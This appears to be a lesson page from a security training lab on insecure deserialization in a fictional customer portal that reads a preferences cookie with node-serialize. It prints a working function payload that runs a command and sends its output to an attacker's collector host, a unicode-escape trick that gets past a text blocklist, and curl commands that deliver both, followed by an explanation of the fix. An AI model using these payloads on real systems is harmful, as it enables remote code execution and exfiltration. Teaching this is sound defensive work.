---
id: insecure-deserialization
category: A08
vulnerability: Insecure deserialization
title: A preferences cookie that node-serialize runs
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 40
needs: prefs
cwe: CWE-502
severity: 5
severity_reason: One cookie runs commands on Nordvik's server, before any sign-in
guide-1-why: Anna asks for the sign-in page and `curl -sI` prints only the headers. Nobody is signed in, and the portal still sets a cookie, `nordvik_prefs`, for the page's theme and language.
guide-2-why: The value is plain base64. Decoded it is JSON, `{"theme":"light","lang":"sv"}`, and every page of the portal reads it back, the sign-in page included.
guide-3-why: The portal hands the text to its preferences service, which reads it with node-serialize. `nodeser.py` writes the same JSON with a theme marked `_$$ND_FUNC$$_`: a function that runs `id` and sends its output to the collector once.
guide-4-why: The same request as before, with the payload as the cookie (`--cookie` prints it in base64). `200`: an ordinary sign-in page. While reading the cookie, node-serialize ran the function.
guide-5-why: The attacker's Callbacks page: one request from the preferences service, `10.68.0.21`, and the path holds the output of `id`, `uid=1000(node)`. Code from a cookie ran on Nordvik's server, before any sign-in.
guide-6-why: The naive fix searches the cookie's text for `_$$ND_FUNC$$_` and refuses it. The same payload, made for this mode, against the naive sign-in page.
guide-7-why: No callback: the search found the flag, so node-serialize never saw the text, and the portal set the cookie back to the default.
guide-8-why: In JSON, `_` is an underscore written as an escape. `--escape` writes the flag that way: the raw text no longer holds `_$$ND_FUNC$$_`, and `JSON.parse` turns it back into exactly that.
guide-9-why: The escaped payload as the cookie. The search runs on the raw text and finds nothing, then node-serialize parses it, and the flag is back.
guide-10-why: A callback again, with `id`'s output. A filter on the text cannot know what a parser will make of it.
guide-11-why: Fixed reads the cookie with `JSON.parse` and an allowlist of two keys and their values. The plain payload first.
guide-12-why: Then the escaped one. Both pages answer `200`, and both cookies are refused and reset to the default.
guide-13-why: No callbacks for Fixed. `JSON.parse` makes strings, numbers and objects, never functions, and a theme that is not `light` or `contrast` refuses the cookie.
summary-vulnerability: The preferences service reads the `nordvik_prefs` cookie with node-serialize, which calls any function the text marks.
summary-exploit: A cookie with a `_$$ND_FUNC$$_` theme runs `id` on the server and reports its output to the attacker's collector.
summary-fix: Fixed uses `JSON.parse` and accepts only a known theme and language.
guide-5-highlight: uid=1000(node)
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html
source: prefs/src/variants/insecure-deserialization
---

## What

Nordvik's customer portal lets each customer pick a theme and the language their invoices are written in. The
choice is kept in the browser, in a cookie called `nordvik_prefs`: the preferences as JSON, in base64. Every page of
the portal reads it, the sign-in page too, so the page looks right before anyone signs in.

The portal does not read the cookie itself. It hands the text to a small internal service, the **preferences
service**, which reads it with [node-serialize](https://www.npmjs.com/package/node-serialize), a package that turns
JSON back into JavaScript objects, **functions included**. A function in node-serialize's format is a string that
starts with `_$$ND_FUNC$$_`, and its `unserialize()` turns such a string back into code with `eval`. If the string
ends in `()`, the function is called right there, while the cookie is being read
([CVE-2017-5941](https://nvd.nist.gov/vuln/detail/CVE-2017-5941); no fixed version was ever released).

This is **insecure deserialization**: data from outside rebuilt into objects by a format that can carry code. The
attacker is Anna Berg, but she needs no account: a cookie is enough. Her terminal makes the requests, and the
Callbacks page in the Victim pane shows what reaches her collector. The payload runs exactly one command, `id` (or
`hostname`), and sends its output once to the collector: nothing interactive, nothing else.

## Demo

**1. Vulnerable.** Anna asks for the sign-in page, headers only:

```attacker-terminal
curl -sI http://10.68.0.12:3000/v/insecure-deserialization/vulnerable/login
```

`200 OK`, and a cookie before anyone signed in: `Set-Cookie: nordvik_prefs=eyJ0aGVtZSI6ImxpZ2h0IiwibGFuZyI6InN2In0=;
Path=/v/insecure-deserialization/vulnerable/`. She decodes it:

```attacker-terminal
echo eyJ0aGVtZSI6ImxpZ2h0IiwibGFuZyI6InN2In0= | base64 -d
```

`{"theme":"light","lang":"sv"}`. The portal sends this text to its preferences service, which reads it with
node-serialize. Anna writes the same JSON, with a theme in node-serialize's function format:

```attacker-terminal
/opt/tools/nodeser.py vulnerable id
```

`{"theme":"_$$ND_FUNC$$_function(){const out=require('child_process').execFileSync('id')…;require('http').get('http://10.68.0.20:8000/oob/vulnerable/'+encodeURIComponent(out))…;return 'light'}()","lang":"sv"}`.
The function runs `id`, sends its output to the collector in the path of one request, and returns `light`, so the
page still has a theme. The `()` at the end calls it. She sends it as the cookie, in base64:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -b "nordvik_prefs=$(/opt/tools/nodeser.py vulnerable id --cookie)" http://10.68.0.12:3000/v/insecure-deserialization/vulnerable/login
```

`200`: the sign-in page, standard theme, nothing unusual. Her collector's Callbacks page:

```attacker-web
loot/oob
```

**Callbacks · vulnerable**: one `GET` from `10.68.0.21`, the preferences service, and the path is the output of
`id`, its spaces as `%20`: `/oob/vulnerable/uid=1000(node)%20gid=1000(node)%20groups=1000(node)`. A cookie ran a
command on Nordvik's server, before any sign-in. Any other command would have run the same way.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The team now searches the cookie's text for the function flag and
refuses it. The same payload, for this mode:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -b "nordvik_prefs=$(/opt/tools/nodeser.py naive id --cookie)" http://10.68.0.12:3000/v/insecure-deserialization/naive/login
```

```attacker-web
loot/oob
```

**No callbacks for naive yet.** The search found `_$$ND_FUNC$$_`, the text never reached node-serialize, and the
portal set the cookie back to the default (the trace shows `prefs: refused the cookie`). But node-serialize does not
read the raw text: it calls `JSON.parse` first, and in JSON `_` is an underscore written as an escape:

```attacker-terminal
/opt/tools/nodeser.py naive id --escape
```

The theme now starts `_$$ND_FUNC$$_`. The raw text holds no `_$$ND_FUNC$$_`; after `JSON.parse` the string
starts with exactly that.

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -b "nordvik_prefs=$(/opt/tools/nodeser.py naive id --escape --cookie)" http://10.68.0.12:3000/v/insecure-deserialization/naive/login
```

```attacker-web
loot/oob
```

**Callbacks · naive**: the same `uid=1000(node)` line. The filter looked at the text; the parser decided what it
meant.

**3. Fixed.** Switch to *Fixed* (press `3`). Both payloads:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -b "nordvik_prefs=$(/opt/tools/nodeser.py fixed id --cookie)" http://10.68.0.12:3000/v/insecure-deserialization/fixed/login
```

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -b "nordvik_prefs=$(/opt/tools/nodeser.py fixed id --escape --cookie)" http://10.68.0.12:3000/v/insecure-deserialization/fixed/login
```

```attacker-web
loot/oob
```

**No callbacks for fixed.** Both pages answered `200` with the standard theme, and both cookies were refused and reset.
A real preference still works: a customer who picks High contrast on the Account page gets
`{"theme":"contrast","lang":"sv"}` in the cookie, and every page has darker text.

## Why

`vulnerable.ts` hands the cookie's text to node-serialize:

```ts
const prefs = unserialize(text);
```

and node-serialize, for every string value, does this:

```js
if(obj[key].indexOf(FUNCFLAG) === 0) {
  obj[key] = eval('(' + obj[key].substring(FUNCFLAG.length) + ')');
```

- `eval` runs whatever follows the flag. A function expression followed by `()` is called on the spot, while the
  cookie is being read, before the portal looks at a single value.
- The cookie comes from the browser, so the attacker writes the code. Any format that can rebuild functions, classes
  or object types from data (node-serialize, Java's `ObjectInputStream`, Python's `pickle`, PHP's `unserialize`,
  .NET's `BinaryFormatter`) has the same problem when the data is not your own.

The naive fix looks for the flag in the text:

```ts
if (text.includes("_$$ND_FUNC$$_")) return null;
```

- It checks the text before it is parsed, and the parser changes the text: `JSON.parse` turns `_` into `_`. The
  same string can be written in many ways, and only the parser's reading counts.
- A blocklist names one way in. The dangerous call, `unserialize` on data from outside, is still there.

## Fix

`fixed.ts` reads the cookie as data, and nothing else:

```ts
value = JSON.parse(text);
if (Object.keys(rest).length > 0) return null;
if (!THEMES.includes(theme as string) || !LANGS.includes(lang as string)) return null;
```

- **No deserializer that can make code.** `JSON.parse` builds strings, numbers, booleans, arrays and objects, never a
  function or a class. node-serialize is not imported at all; upgrading it would not help, because no version reads
  functions safely.
- **An allowlist, not a blocklist.** The cookie may hold `theme` and `lang`, each with one of two values. Anything
  else, an extra key or a theme of `_$$ND_FUNC$$_…`, refuses the whole cookie, and the portal sets the default again.
- **Better still: nothing to read.** Preferences that matter can live on the server with the customer's account. A
  value that must travel through the browser can be signed (the unsigned-cookie lesson) so it is never the client's
  to write.
- The preferences service also runs each read in a child process with Node's permission model, nothing in its
  environment but `PATH` and `HOME`, and a 3-second limit. That limited what the payload could reach; it did not stop
  it from running.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Never deserialize data from outside with a format that can rebuild code or types: node-serialize, `pickle`,
  `ObjectInputStream`, PHP's `unserialize`, `BinaryFormatter`.
- Use a data-only format (JSON with `JSON.parse`) and check the result against an allowlist of keys and values.
- A filter on the raw text is not a fix: the parser decides what the text means, and escapes get past the filter.
- Keep state that matters on the server, or sign what must travel through the client.
- Weakness: [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html); the
  package's flaw is [CVE-2017-5941](https://nvd.nist.gov/vuln/detail/CVE-2017-5941).
- Further reading: the [OWASP Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html).
